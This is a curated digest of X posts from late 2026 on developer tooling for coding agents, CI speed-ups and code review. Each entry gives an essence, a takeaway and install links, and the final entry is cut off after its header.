- **[Joggernaut: CI-speed skills built from OpenAI, Linear and Shopify fixes](https://x.com/mattgapp/status/2124976587666063711)** 🎬 ⭐  
  `Matt Gapp` · `2026-11-23` · `11 replies · 18 reposts · 328 likes · 522 bookmarks · 24K …`
  - **Essence:** Matt Gapp introduces Joggernaut, a set of skills that find the root causes of slow CI. It is based on learnings from teams at OpenAI, Linear, Shopify and others. His claimed results: OpenAI median CI from about 10 to 4.5 minutes, Linear about 87K runner-minutes a month saved, Shopify Ruby LSP from about 30 to 20 minutes with the same 18,329 tests, Sidelab from 68 to 15 minutes. At Boardy, PR caches had missed all year. Install in Claude Code with /plugin marketplace add usejog/joggernaut, then /plugin install jog@joggernaut, then /jog:ci-diagnose. For Codex, run npx skills add usejog/joggernaut -g -y -a codex. It is MIT licensed with no telemetry, and you do not need the Jog product. One …
  - **Takeaway:** A ready skill pack for the CI-under-2-minutes trend. The numbers are the team's own claims.
  - **Try it:** [github.com/usejog/joggernaut](https://github.com/usejog/joggernaut)
  - 🏷 ci, skills, github-actions, performance
- **[/summarize-pr: a skill that turns a PR into a story of code and decisions](https://x.com/pabcrab/status/2124615831900369326)** 🎬  
  `Pablo Caballero` · `2026-11-22` · `29 replies · 19 reposts · 1,080 likes · 1,844 bookmarks · …`
  - **Essence:** Pablo Caballero says he reviews PRs 5x faster with /summarize-pr, a skill in the MeLlamoPablo/skills repo. His idea: only about 20% of the code is important and 80% is mechanical, and AI reviewers check that the 80% follows the 20%. The skill makes a page that mixes the code with the reason for each change, and it lists implicit decisions with their own UI. The PR description stays human-written, and the skill removes AI slop from it. He also uses it to write walkthroughs of his own PRs and sends colleagues the summary. He plans to auto-run it when he is tagged on a PR. He says Opus 5.5 was the turning point, but humans still own high-level decisions. Replies doubt it. One says to let AI …
  - **Takeaway:** A review workflow that focuses on the 20% of code that matters. Tune what counts as important for your project.
  - **Try it:** [github.com/MeLlamoPablo/skills](https://github.com/MeLlamoPablo/skills)
  - 🏷 code-review, skills, pull-requests, opus
- **[stageshow and limora: two design skills for coding agents](https://x.com/adrien_ninet/status/2124549512375279784)**  
  `Adrien Ninet` · `2026-11-22` · `6 replies · 7 reposts · 353 likes · 874 bookmarks · 24.4K …`
  - **Essence:** Adrien Ninet answers a quoted question from luna, who wants a design skill that makes a site look less like AI. He names two: stageshow (benji.org/stageshow) and the limora AI skills community (limora.ai), where you can also make your own. In his follow-up he says prompt quality sets design quality. You describe a UI element in your own words and get its real name, its API reference and a prompt for your coding agent. He calls this very useful when you recreate a design. Two readers agree: one backs stageshow, and one used a limora skill in a project.
  - **Takeaway:** Two skills to try when agent-built UI looks generic. The proof is only reader praise.
  - **Try it:** [benji.org/stageshow](https://benji.org/stageshow) · [limora.ai/app/community?tab=skills](https://limora.ai/app/community?tab=skills)
  - 🏷 design-skills, frontend, ui, agents
- **[Strict: run GitHub Actions for free on spare Macs and Linux boxes](https://x.com/jjeremycai/status/2124550422392086974)**  
  `Jeremy Cai` · `2026-11-22` · `18 replies · 5 reposts · 173 likes · 217 bookmarks · 12.4K …`
  - **Essence:** Jeremy Cai kept hitting limits on GitHub Actions and Blacksmith, so he built Strict (strict.ai). It runs CI on spare Macs and Linux machines, locally or over Tailscale, and he claims it is 2-3x faster than cloud runners. It costs $0 a minute. The site says no account is needed, and lists self-healing disk cleanup, auto load-balancing and Tailnet build caching. You manage the fleet from a Mac app, a CLI and a web console. He points to Whatnot's move to self-hosted M1 runners as earlier work. He says Tailscale is optional in the app and helps with device discovery, remote install and privacy. One reader asks why Tailscale is needed, because GitHub runners only make outbound connections. The …
  - **Takeaway:** Free CI on hardware you already own. Check the Tailscale need and the minimum machine specs first.
  - **Try it:** [strict.ai](https://strict.ai/) · [medium.com/whatnot-engineering/migrating-ios-github …](https://medium.com/whatnot-engineering/migrating-ios-github-actions-to-self-hosted-m1-macs-runners-f75fbb00ab1b)
  - 🏷 ci, github-actions, self-hosted, tailscale
- **[Taar: a self-hosted, encrypted OTP relay for phones and family devices](https://x.com/zodvik/status/2124439810333122754)**  
  `Nikhil Bafna` · `2026-11-22` · `76 replies · 58 reposts · 1,078 likes · 929 bookmarks · …`
  - **Essence:** Nikhil Bafna built Taar (तार), an open-source private line for the home. An OTP that lands on his phone shows up at once on his laptop and his wife's phone, with no WhatsApp forwarding. It is encrypted and self-hosted, and the relay runs on a Cloudflare Worker on the free tier. It works on Android only. He says iOS does not allow SMS reads and Shortcuts might help. Auto-share is optional, and he compares the risk to a password manager. Replies raise risk: access to one device exposes the OTPs, it may defeat the purpose of an OTP, and one reader says to host it inside a tailnet. Another reader asks for a per-device key and a revoke button. One reader says Airtel switched off SMS for NRIs …
  - **Takeaway:** A neat N=1 tool, but it moves a second factor onto more devices. Read the replies on risk before use.
  - **Try it:** [github.com/midplane/taar](https://github.com/midplane/taar)
  - 🏷 otp, self-hosted, cloudflare-workers, android
- **[emulate adds local OpenAI and Anthropic API mocks for deterministic agent tests](https://x.com/lahfir/status/2123598225756262681)** 🎬 ⭐  
  `Lahfir` · `2026-11-20` · `20 replies · 36 reposts · 318 likes · 311 bookmarks · 58.4K …`
  - **Essence:** Lahfir adds local OpenAI and Anthropic APIs to emulate. They give scripted, deterministic replies, so you can test AI apps with no API keys, no network and no token spend. Run npx emulate --service ai. It covers OpenAI Responses and Chat and Anthropic Messages, and you swap one baseURL while you keep the real SDK. It supports tool loops, structured output and reasoning. You can inject 429s with retry-after, set stream timing, and force stalls and cuts. Seeded variants repeat the same order every run. In tests use createEmulator(), assert on calls at /_ai/calls and change rules at /_ai/rules. It runs next to 14 other local services such as GitHub, Slack, Stripe and AWS. Multi-modality is …
  - **Takeaway:** A way to test retry, stream and tool-loop code without spending tokens. It does not fix non-deterministic real models.
  - **Try it:** [github.com/vercel-labs/emulate](https://github.com/vercel-labs/emulate) · [emulate.dev/docs/ai](https://emulate.dev/docs/ai)
  - 🏷 testing, mock-api, openai, anthropic, ci
- **[Vercel Board: a message board and task primitive for teams of agents](https://x.com/vercel/status/2123234769236619673)** 🎬 ⭐  
  `Vercel` · `2026-11-19` · `225 replies · 381 reposts · 2,744 likes · 3,533 bookmarks · …`
  - **Essence:** Vercel launches Board (18 Nov 2026), an experimental message board for people and agents. Vercel built it for its own security agents and for the v0 software factory, which now merges over 50% of its PRs. Board is a headless message store. It has channels and threads, and labels track status and PRs. Agents use a CLI or JS SDK: they claim a ready task, post updates, renew a lease and complete the task. Add the skill with npx skills add vercel/board, and open a viewer with npx @vercel/board inspect. Watchers wake agents on new replies or label changes, and agents can schedule follow-ups, such as a CI check after a PR. Grants control access for humans and agents, and Slack sync works both …
  - **Takeaway:** A shared task and thread store for agent fleets. Experimental, but it shows where agent coordination is going.
  - **Try it:** [vercel.com/blog/introducing-vercel-board](https://vercel.com/blog/introducing-vercel-board)
  - 🏷 vercel, agents, multi-agent, coordination
- **[Bombadil 0.8.0: up to 4x faster browser fuzzing and compressed traces](https://x.com/owickstrom/status/2123389608549343504)**  
  `Oskar Wickström` · `2026-11-19` · `8 replies · 31 reposts · 322 likes · 397 bookmarks · 45.8K …`
  - **Essence:** Oskar Wickström announces Bombadil 0.8.0 from Antithesis. Browser fuzzing is up to 4x faster and TUI fuzzing 2x faster. Binary compressed traces save disk space and I/O. He advises you to try it with chrome-headless-shell and links the doc page. One reply says 2026 is the year of property testing. The thread has little other discussion of Bombadil.
  - **Takeaway:** A speed-focused release of a property-based browser tester. Docs describe the headless setup.
  - **Try it:** [github.com/antithesishq/bombadil/releases/tag/v0.8.0](https://github.com/antithesishq/bombadil/releases/tag/v0.8.0) · [antithesishq.github.io/bombadil/browser/4.5-running …](https://antithesishq.github.io/bombadil/browser/4.5-running-with-chrome-headless-shell.html)
  - 🏷 fuzzing, property-testing, browser-testing, antithesis
- **[Autosana Mobile Sandboxes: cloud iOS and Android devices for coding agents (beta)](https://x.com/autosanaai/status/2123142626748903436)** 🎬  
  `Autosana (YC S25)` · `2026-11-18` · `12 replies · 15 reposts · 111 likes · 116 bookmarks · 43.8K …`
  - **Essence:** Autosana (YC S25) launches Mobile Sandboxes in beta. A coding agent gets direct access to cloud iOS and Android devices to build, test and iterate on features, with no local infra. You can start free at autosana.ai, and the docs are at docs.autosana.ai/sandboxes. Replies are short congratulations with no technical discussion.
  - **Takeaway:** Device access for agents in the cloud. Beta, so check device limits and pricing.
  - **Try it:** [autosana.ai](https://autosana.ai/) · [docs.autosana.ai/sandboxes](https://docs.autosana.ai/sandboxes)
  - 🏷 mobile-testing, agents, ios, android, sandbox
- **[Firecrawl Local: a Rust scraper that runs on your machine for agents](https://x.com/firecrawl/status/2123096169630912637)** 🎬 ⭐  
  `Firecrawl` · `2026-11-18` · `245 replies · 523 reposts · 5,617 likes · 8,477 bookmarks · …`
  - **Essence:** Firecrawl rebuilt its repo so agents can scrape locally. Claims: a Rust scrape primitive 37x faster than self-hosted Firecrawl, 230x less memory (11 MB idle), 100% open source, and compatible with its MCP server and SDKs. A quickstart is at docs.firecrawl.dev/quickstarts/firecrawl-local. The post has 868K views and 5.6K likes. One reply praises Firecrawl for lowering its own moat. Other reader questions stay open in the capture: what 'local' means, whether it is free, and whether it renders JavaScript pages.
  - **Takeaway:** Local, low-memory scraping for agents from a known vendor. Test JavaScript rendering before you rely on it.
  - **Try it:** [github.com/firecrawl/firecrawl](https://github.com/firecrawl/firecrawl) · [docs.firecrawl.dev/quickstarts/firecrawl-local](https://docs.firecrawl.dev/quickstarts/firecrawl-local)
  - 🏷 scraping, rust, mcp, open-source, agents
- **[OpenQodex: open-source AI code review that runs on your own Claude Code or Codex plan](https://x.com/siddhantmohan1/status/2130328936668373463)**  
  `Siddhant Mohan` · `2026-12-08` · `1 reply · 4 bookmarks · 461 views`
  - **Essence:** Hammad says his team wants to sign with a code review bot. They already tried Greptile and CodeRabbit. Siddhant Mohan replies and suggests an open-source option first. He built OpenQodex and says so in the reply. It is free under Apache-2.0 and runs reviews on your own Claude Code or Codex plan, so there is no per-review contract. The GitHub page says a separate reviewer checks your change before you push, in Claude Code, Codex, Cursor, Cline and Goose. A GitHub Action also reviews pull requests in your own CI. You can host it yourself, and it has no server of its own. In a follow-up, the author asks Hammad to run it on the same PRs that Greptile and CodeRabbit saw. He asks Hammad to report …
  - **Takeaway:** A free alternative to paid code review bots. This is a self-promotion reply, so test it on your own PRs before you trust it.
  - **Try it:** [github.com/openqodex/openqodex](https://github.com/openqodex/openqodex)
  - 🏷 code-review, open-source, claude-code, codex, github-action
- **[freeapi.so: free Reddit, TikTok and YouTube data APIs for agents (Monid)](https://x.com/alaymanguy/status/2130192514326163515)**  
  `Aniket Pawar` · `2026-12-08` · `12 replies · 19 reposts · 208 likes · 499 bookmarks · 26K …`
  - **Essence:** Aniket Pawar posts freeapi.so with hype lines such as 'thank me later' and 'this is free'. The site is the Free Social API from Monid. It gives an agent Reddit search, subreddit posts, post, comment and user calls. It also gives TikTok search, profile, video, comment and transcript calls, and YouTube search and video calls. Each call lists a small price, such as $0.0003, and shows $0.00 as the cost. One key replaces many sign-ups. A setup line tells the agent to read monid.ai/SKILL.md first. Replies doubt the claim. One reader asks what is free about it. Another jokes that his wallet said thank you. A third reader copies the post for his own tools. One reply is a hiring ad.
  - **Takeaway:** A free data layer for agents that need social content. Read the terms for rate limits before you build on it.
  - **Try it:** [freeapi.so](https://freeapi.so/) · [monid.ai/SKILL.md](https://monid.ai/SKILL.md)
  - 🏷 free-api, reddit, tiktok, youtube, monid, agents
- **[Zed's Delta: review and merge code inside agent threads instead of pull requests](https://x.com/zeddotdev/status/2130377751869739132)** ⭐  
  `Zed` · `2026-12-08` · `14 replies · 57 reposts · 1,123 likes · 954 bookmarks · …`
  - **Essence:** Zed quotes ThePrimeagen, who wrote 'there are no PRs in the future'. Zed answers that there are no PRs in the present and links Richard Feldman's blog post 'Pull Requests: The Good Parts' (8 Dec 2026). The post describes the Delta workflow. A developer does not push a branch and switch to a browser to answer comments. The developer @-mentions a teammate in the agent thread. The teammate asks the agent how the work functions and gets answers without the author. The team merges after automated checks pass. Agents can resolve merge conflicts if they have enough context. A follow-up links Delta, the new agentic development environment from Zed. Replies push back. One says it works only in …
  - **Takeaway:** Delta aims to drop the PR ceremony and keep two good parts: team discussion and checked merges. Read the blog for the full flow.
  - **Try it:** [delta.dev/blog/pull-requests-the-good-parts](https://delta.dev/blog/pull-requests-the-good-parts) · [delta.dev](https://delta.dev/)
  - 🏷 zed, delta, pull-requests, agents, code-review
- **[59 custom lint rules that make an agent-written codebase enforce its own architecture](https://x.com/0xRajat/status/2130248604271161623)** ⭐  
  `Rajat Gupta` · `2026-12-08` · `56 replies · 30 reposts · 638 likes · 1,346 bookmarks · …`
  - **Essence:** Rajat Gupta says custom lint rules are one of the best ways to scale code quality with coding agents. He lists 59 rules in seven groups. Architecture: no business logic in controllers, no circular dependencies, no cross-layer imports. Database and performance: no queries in loops, no select *, pagination, no unbounded promise concurrency. Security: authorization middleware, schema validation at API boundaries, no secrets in code. Reliability: no empty catch blocks, idempotency keys for payments, structured logging. Design: no arbitrary Tailwind values, accessible labels. Code quality: no ts-ignore, no skipped tests without an issue, branded IDs. AI applications: no LLM calls outside a …
  - **Takeaway:** A ready checklist of enforceable rules for agent-heavy repos. Pick the rules that match your stack and write them as custom lint checks.
  - 🏷 lint-rules, eslint, agents, code-quality, architecture
- **[Slackboard: a Slack-style channel and thread client for any Vercel Board](https://x.com/mylesndav/status/2129286770781290752)**  
  `Tochi` · `2026-12-05` · `17 likes · 52 bookmarks · 1,522 views`
  - **Essence:** Tochi tried Vercel Board and built a Slack-like interface for it, because everyone already knows how to use Slack. He says that an interface that looks, feels and works like Slack is just Slack. The bookmarked post has no text. It shows only the GitHub card for mylesndavid/slackboard. The repo describes Slackboard as a Slack-style channel-and-thread client for any vercel/board. The post has no replies in the capture and only 52 bookmarks. Read X-446 for the Vercel Board itself.
  - **Takeaway:** A small front end that gives Vercel Board a familiar chat layout. Useful if your team wants agent threads in a Slack-like view.
  - **Try it:** [github.com/mylesndavid/slackboard](https://github.com/mylesndavid/slackboard)
  - 🏷 vercel-board, slack, agents, client, open-source
- **[hookc: one C binary cuts Claude Code hook time from 251 ms to 4 ms](https://x.com/dreamyskyline/status/2128539761963098374)** ⭐  
  `A` · `2026-12-03` · `35 replies · 67 reposts · 1,684 likes · 2,700 bookmarks · …`
  - **Essence:** The post says you can save about 250 ms on each Claude Code bash call. Replace the Python PreToolUse and PostToolUse hooks with one compiled C binary: 251 ms falls to 4 ms on Linux and 2.3 ms on Mac, with the same safety checks. Three more fixes did the rest. Split the session-start checks onto a small cache (5.3 s to 220 ms). Use VACUUM INTO and zstd for SQLite backups, and gate parallel builds on Linux CPU pressure (PSI above 40%). Strip boilerplate from subagent worktree CLAUDE.md files (15.7 KB to 195 B). The self-thread publishes the repo, hookc. It works with your current hooks and gives a bench for settings.json. The GitHub page calls it a native gate that skips the real hook when a …
  - **Takeaway:** Hook start-up time adds up over thousands of tool calls. Measure your own hooks first, then try the gate.
  - **Try it:** [github.com/abhaymettu/hookc](https://github.com/abhaymettu/hookc) · [code.claude.com/docs/en/hooks](https://code.claude.com/docs/en/hooks)
  - 🏷 claude-code, hooks, performance, c, sqlite
- **[Forma (now Sculta): a Rust rewrite of Blender modeling for agents, about 1.7 MB and 77x faster](https://x.com/WrongNebula/status/2128203228391395390)** 🎬 ⭐  
  `꙲` · `2026-12-02` · `329 replies · 966 reposts · 8,809 likes · 12.6K bookmarks · …`
  - **Essence:** WrongNebula says he rewrote Blender in Rust at 1.1 MB, 800x smaller. He claims it is 77x faster, uses 100x less RAM and saves up to 15.5x tokens. Agents made it for agents. It is open source and includes a skill.md. In the thread, he says it covers modeling only and that a headless rendering rewrite comes next. A demo used Forma and Gemini 4 Neon (medium) for $1.54 (2,051,709 tokens) in 9 minutes. He estimates savings of $3.76 against Blender MCP or CLI. The repo README now names the tool Sculta. It lists about 1.7 MB native and a cold start of 15.3 ms against 1,306.8 ms for headless Blender. These are the author's own benchmarks. Ryan Florence's agent tried it in a game and said to keep …
  - **Takeaway:** A narrow tool, not a Blender replacement. It suits agents that build simple hard-surface props with few tokens.
  - **Try it:** [github.com/wrong-nebula/forma](https://github.com/wrong-nebula/forma)
  - 🏷 blender, rust, 3d, agents, mcp
- **[Ready Board: a macOS menu bar app that shows which of your PRs can be merged](https://x.com/th_clarence/status/2128067868655050828)** 🎬  
  `Clarence` · `2026-12-02` · `8 replies · 1 repost · 47 likes · 21 bookmarks · 2,222 views`
  - **Essence:** Clarence made a menu bar app that shows which of his pull requests are ready to merge. It is open source. He says you can fork it and send it to your agent to customize it. The GitHub README says a Cloudflare Worker rebuilds the board on each GitHub pull request, review or check event, and once each minute. The menu bar app and a web page read that board. Fixed rules sort the PRs, with no AI. The tabs are Ready, Share, Pre-check and Drafts, and they handle Devin PRs as well. The replies add no detail. Two replies are unrelated posts.
  - **Takeaway:** A small, rule-based board for review status. Fork it if you want a merge queue in your menu bar.
  - **Try it:** [github.com/theodorusclarence/readyboard](https://github.com/theodorusclarence/readyboard)
  - 🏷 menu-bar, pull-requests, cloudflare-workers, github, macos
- **[setup-eatmydata: one GitHub Actions line that makes fsync a no-op for faster database tests](https://x.com/DanielLockyer/status/2128085519448117722)**  
  `Daniel Lockyer` · `2026-12-02` · `13 replies · 7 reposts · 135 likes · 204 bookmarks · 20.2K …`
  - **Essence:** Daniel Lockyer releases setup-eatmydata, a one-line speedup for write-heavy GitHub Actions jobs. The action installs eatmydata and makes fsync() and related calls no-ops for the rest of the job. You lose durability, but CI runners are thrown away. He claims SQLite inserts are 7x faster, MySQL 3x and Postgres migrations 2x. The README has three scopes: env sets LD_PRELOAD for later steps, system writes /etc/ld.so.preload and outlives the job on self-hosted runners, and none only installs it. Replies warn about limits. One says it hides durability bugs and fsync error handling. Another asks about tests that kill the database in the middle of a write. The author says not to use it for that …
  - **Takeaway:** Use it on throwaway CI jobs with slow database tests. Do not use it on jobs that test crash recovery or durability.
  - **Try it:** [github.com/lockyer-labs/setup-eatmydata](https://github.com/lockyer-labs/setup-eatmydata)
  - 🏷 github-actions, ci, fsync, sqlite, postgres
- **[ane-native: run models on the Apple Neural Engine from C and C++, 43% faster than CoreML](https://x.com/paoloanzn/status/2127807913230209418)** 🎬 ⭐  
  `Paolo` · `2026-12-01` · `50 replies · 153 reposts · 1,583 likes · 1,152 bookmarks · …`
  - **Essence:** Paolo open sources ane-native. He says the work of gpt-6.2 astra fully unlocked the Apple Neural Engine. You can run model inference on it from C and C++ code without Apple's CoreML framework. He claims it is 43% faster than the same implementation on CoreML. He says the team reverse-engineered the full undocumented ANE system API into a library. In the thread, he says you do not run LLMs on it, because the ANE is made for efficient inference of small models. He also built a scratch research compiler for it. Replies add work. One reader builds a verified optimizing compiler for the ANE (aurora-silicon/vane). Another added speech transcription in a pull request. Two readers ask if it is …
  - **Takeaway:** A direct path to the ANE for small models. It uses undocumented APIs, so expect breaks on OS updates and check the terms.
  - **Try it:** [github.com/paoloanzn/ane-native](https://github.com/paoloanzn/ane-native) · [github.com/aurora-silicon/vane](https://github.com/aurora-silicon/vane)
  - 🏷 apple-neural-engine, reverse-engineering, coreml, c, on-device-ai
- **[Warp open-sources /merge-risk: score a PR on alignment, impact, verification, rollback cost and …](https://x.com/BHolmesDev/status/2126300774732906839)**  
  `Ben Holmes` · `2026-11-27` · `19 replies · 22 reposts · 512 likes · 1,051 bookmarks · …`
  - **Essence:** Ben Holmes (Warp) open-sources /merge-risk and quotes sathvik, who describes the idea. Use a risk analysis on every PR to decide how deeply to read it, instead of a normal review. The warp.dev page says to run the skill on any pull request to rate alignment, impact, verification, rollback cost and error detection. The page shows results such as 'Alignment good: matches the issue and PR description.' In the thread, Ben says the skill is about two weeks old. He says it cites Matt Pocock's PR skill as inspiration, mainly for blast radius. A reader asks why the skill metadata names Matt Pocock as the author. Others like it. One says merge risk is the sort order that review queues need. One …
  - **Takeaway:** A reusable way to rank PRs by risk and focus review time. Try it with your review queue.
  - **Try it:** [warp.dev/merge-risk](https://warp.dev/merge-risk)
  - 🏷 merge-risk, code-review, skills, warp, pull-requests
- **[rsrc: a CLI and agent skill that lets agents read X, Reddit, Hacker News, YouTube and more](https://x.com/samuelxzhang/status/2126342689159344501)** 🎬 ⭐  
  `Samuel Zhang` · `2026-11-27` · `63 replies · 98 reposts · 1,634 likes · 2,391 bookmarks · …`
  - **Essence:** Samuel Zhang introduces rsrc, a free and open-source CLI and agent skill. It lets agents read X, Reddit and five other sites that web search covers poorly. The README lists X, Reddit, Hacker News, YouTube and four more sources. Each command prints one JSON object with the text, author, date and engagement of each item. Install it with uv tool install research-sources. It needs Python 3.11 or newer and no API keys, but X search, Reddit search and TikTok need your own session. The README claims that most lookups take less than a second. It says rsrc is 2 to 12 times faster than Agent-Reach on X and Reddit. It also reports no false success in 264 test runs. Replies ask how it passes the X API …
  - **Takeaway:** A handy research layer for agents. Use a spare account for the sources that need a session.
  - **Try it:** [github.com/SamuelZ12/research-sources](https://github.com/SamuelZ12/research-sources)
  - 🏷 agent-skill, cli, research, reddit, hacker-news
- **[Kapso: WhatsApp numbers for agents with two commands (a paid ad from June)](https://x.com/kapso_com/status/2067287959615709213)**  
  `Kapso` · `2026-06-17` · `186 replies · 309 reposts · 2,295 likes · 1,684 bookmarks · …`
  - **Essence:** Kapso posted this ad on 17 Jun 2026. The link carries paid social tags. The text is: 'WhatsApp numbers for agents. npm install -g @kapso/cli, kapso setup. Done, your agent has WhatsApp.' The Kapso site says it is the fastest way to add official WhatsApp to a product. It lists a connection in 2 minutes, more than 60,000 developers, and routes for Codex, Claude Code, MCP and CLI. The ad reached 12.5M views. Replies praise the two-command setup. Two replies make the same complaint: the writer wants the agent to use his own WhatsApp, not a new number. One reader says another tool is better. Two replies are bot-style comments.
  - **Takeaway:** A fast way to give an agent its own WhatsApp number. It is an ad, so check pricing and WhatsApp business rules first.
  - **Try it:** [kapso.com](https://kapso.com/)
  - 🏷 whatsapp, agents, cli, kapso, messaging
- **[Axiomatic design check: ask an AI if a repo's design matrix is lower triangular](https://x.com/goldengrape/status/2125757143051809049)**  
  `goldengrape` · `2026-11-26` · `57 replies · 90 reposts · 1,328 likes · 2,169 bookmarks · …`
  - **Essence:** The goldengrape post (X translated it from Chinese) gives a quick coupling test. Give any open-source project link to ChatGPT or Gemini. Ask it to list the functional requirements and do an MIT Axiomatic Design analysis. Then ask whether the design matrix is lower triangular. Only a lower triangular or diagonal matrix is uncoupled. A strongly coupled project is like an old pirate ship that must turn the whole ship to fire a cannon. He says t3 code is a total mess. In the thread, a design matrix full of X marks killed his wish to refactor, so he will let an agent do it. A lower triangular result makes maintenance easy. A diagonal result lets you swap parts on the fly. Two readers ran the …
  - **Takeaway:** A cheap architecture review you can run on any repo. The result is only as good as the model's analysis, so check the matrix yourself.
  - 🏷 axiomatic-design, coupling, architecture, refactoring, code-review
- **[GitHub Next Projections: agents show a diff as a visualization instead of text](https://x.com/GitHubNext/status/2130811941010772209)** 🎬  
  `GitHub Next` · `2026-12-09` · `40 replies · 116 reposts · 1,838 likes · 1,760 bookmarks · …`
  - **Essence:** GitHub Next posts a demo with the line 'Code diffs are kinda 🥱' and a link to gh.io/projections. A projection turns a change into a visual view that an agent builds for you. In the thread, GitHub Next says a built-in projection draws .NET dependency-injection containers, and you can plug your own analyzer in as a custom extractor. The key trick: have an agent draw the diff this way, commit the visualization to the repo and run it again and again without more tokens. Replies show that others had the same idea. RedEagle-dh shares atlas-reviewer, and one reader links codescope. Two more readers want to try it.
  - **Takeaway:** Try it on a pull request where the text diff is hard to read. Commit the visualization to reuse it for free.
  - **Try it:** [gh.io/projections](gh.io/projections) · [github.com/RedEagle-dh/atlas-reviewer](github.com/RedEagle-dh/atlas-reviewer) · [github.com/pminkov/codescope](github.com/pminkov/codescope)
  - 🏷 github-next, projections, diff-visualization, code-review, coding-agents
- **[pstack: nine Claude Code skills that make an agent prove its own work](https://x.com/ziwenxu_/status/2130956673384657281)** ⭐  
  `Ziwen` · `2026-12-10` · `15 replies · 15 reposts · 338 likes · 500 bookmarks · 26.1K …`
  - **Essence:** ziwenxu_ says his team ships a large amount to production each month with pstack. The idea: if the agent cannot prove its work, you babysit it all day. Flow: run /setup-pstack once to pick models, use /poteto-mode for real tasks and /poteto-help when lost. The skills are /sharpen (tighten the prompt), /architect (sketch types and file layout first), /teach, /how, /why (answers from commits and PR talks), /recall (where did I leave off), /create-verification-skill (run the app like a user), /technical-writing and /blast-radius (what else can this break before merge). Typical flow: sharpen, architect, build in poteto-mode, then verify. Install: /plugin marketplace add cursor/plugins, then …
  - **Takeaway:** The verification skill is the part to copy. Read each skill before you install it.
  - **Try it:** [github.com/cursor/plugins](github.com/cursor/plugins)
  - 🏷 pstack, claude-code, agent-skills, verification, plugins
- **[Stop Spotlight from indexing repos and agent folders with one Claude prompt](https://x.com/NicolasZu/status/2131267717785153752)**  
  `Nicolas Zullo` · `2026-12-11` · `35 replies · 38 reposts · 1,176 likes · 2,734 bookmarks · …`
  - **Essence:** NicolasZu says agentic coding on a Mac makes Spotlight index repos and node_modules again and again. This burns CPU, battery and SSD writes. His prompt asks the agent to: use mdfind to find which code, worktree and AI-app folders (Claude, Codex, T3 Code, Cursor, Antigravity, including ~/Library/Application Support) are indexed, skip hidden dotfiles that already show 0, and show file counts. Then exclude the noisy folders in System Settings, Spotlight, Search Privacy (with Computer Use if available). It must not rename folders to .noindex or use .metadata_never_index. Last, verify with mdfind that the excluded folders show 0 while /Applications stays searchable. He says Spotlight caused …
  - **Takeaway:** The audit step is the value. The fix itself takes two minutes by hand: add your repo root to Search Privacy.
  - 🏷 spotlight, macos, mdfind, performance, coding-agents
- **[e2e publishes its pr-review agent skill (SKILL.md)](https://x.com/o_kwasniewski/status/2131385804165685757)**  
  `Oskar` · `2026-12-11` · `2 replies · 8 likes · 9 bookmarks · 250 views`
  - **Essence:** In a thread about PR review, simciudev says he thought about a tool like codersbbit but never built it, and asks for a shared setup. o_kwasniewski replies that the skill is public: .dev/skills/pr-review/SKILL.md in the e2e-inc/e2e repository. The e2e project is an open-source testing framework for web, mobile and desktop (Apache-2.0). The reader thanks him, and another reader calls it a really nice skill. The post is short, with 250 views and 9 bookmarks.
  - **Takeaway:** A real, production PR-review skill file that you can read and adapt.
  - **Try it:** [github.com/e2e-inc/e2e/blob/main/.dev/skills/pr-review/SKILL …](github.com/e2e-inc/e2e/blob/main/.dev/skills/pr-review/SKILL.md)
  - 🏷 pr-review, agent-skills, e2e, skill-md, open-source
- **[GitHub Actions hack: turn on metacopy for up to 5x faster Docker chown and chmod](https://x.com/DanielLockyer/status/2131674983709704382)**  
  `Daniel Lockyer` · `2026-12-12` · `5 replies · 3 reposts · 92 likes · 91 bookmarks · 6,433 …`
  - **Essence:** DanielLockyer shares a GitHub Actions step for Docker builds: turn on metacopy, which gives up to a 5x speed gain for chown and chmod operations. Use it as 'lockyer-labs/github-actions-hacks/docker@v0.5.0'. The repository holds measured tweaks that make GitHub-hosted runners faster, for example nodiscard and parallel git checkout (MIT, 61 stars). The post includes one image. The only reply gives praise, so there is no outside test.
  - **Takeaway:** A one-line CI speed-up. Pin the version, and measure it on your own build before you trust it.
  - **Try it:** [github.com/lockyer-labs/github-actions-hacks](github.com/lockyer-labs/github-actions-hacks)
  - 🏷 github-actions, docker, ci-speed, metacopy, build-performance
- **[Google Cloud: seven ways to review a massive agent-written PR (11,000-line example)](https://x.com/GoogleCloudTech/status/2133604470655180843)** 🎬 ⭐  
  `Google Cloud Tech` · `2026-12-17` · `38 replies · 189 reposts · 2,004 likes · 3,966 bookmarks · …`
  - **Essence:** A Google Cloud Tech article by ykdojo. Small PRs are still best. Ask first if a PR can be split. If not, slice the review in layers with Gemini. (1) Run several AI reviewers in parallel that vote on severity, and flag only what many agree on. (2) Question the diff in an agent. A sample prompt is 'Why is this state change guaranteed here?' (3) Have the AI write a TESTING.md that lists every test suite and what it proves, then read it first. (4) Use the open-source repo-walkthrough tool to turn the repo or diff into a graph and video. (5) Run visual QA across phone, tablet and laptop viewports with sub-agents. (6) Convert long notes to audio review with a checkbox for each paragraph. (7) Do a …
  - **Takeaway:** Layer 3 (TESTING.md first) and layer 1 (severity voting) are the cheapest to copy.
  - **Try it:** [github.com/GoogleCloudPlatform/devrel-demos/tree/main/agents …](github.com/GoogleCloudPlatform/devrel-demos/tree/main/agents/repo-walkthrough) · [github.com/GoogleCloudPlatform/devrel-demos/pull/1567](github.com/GoogleCloudPlatform/devrel-demos/pull/1567)
  - 🏷 code-review, agent-generated-code, large-prs, gemini, repo-walkthrough
- **[land: skip the tests that a PR cannot affect (93% skipped on 2,500 replayed PRs)](https://x.com/Palanikannan_M/status/2133646340400058851)**  
  `Palani — oss/acc` · `2026-12-17` · `4 likes · 4 bookmarks · 323 views`
  - **Essence:** Palanikannan_M says he replayed 2,500 real pull requests across 50 open-source repositories. His tool watches what each test reads in the Linux kernel, so it needs no Bazel and no build file. It skipped 93% of the tests, and the CI bill fell from $828 to $9.61. You can try the tool, named land ('faster merges and CI for coding agents'), free at useland.dev. The result is the author's own replay, and the post has 323 views.
  - **Takeaway:** A promising CI idea with only the author's numbers so far. Test it on one repo before you trust it.
  - **Try it:** [useland.dev](useland.dev)
  - 🏷 ci, test-selection, coding-agents, cost-reduction, land
- **[Use Cloudflare WARP on an iPhone in India with wgcf and the WireGuard app](https://x.com/AmritNigam2/status/2134212118337773798)**  
  `Amrit Nigam` · `2026-12-19` · `16 replies · 5 reposts · 75 likes · 98 bookmarks · 11.8K …`
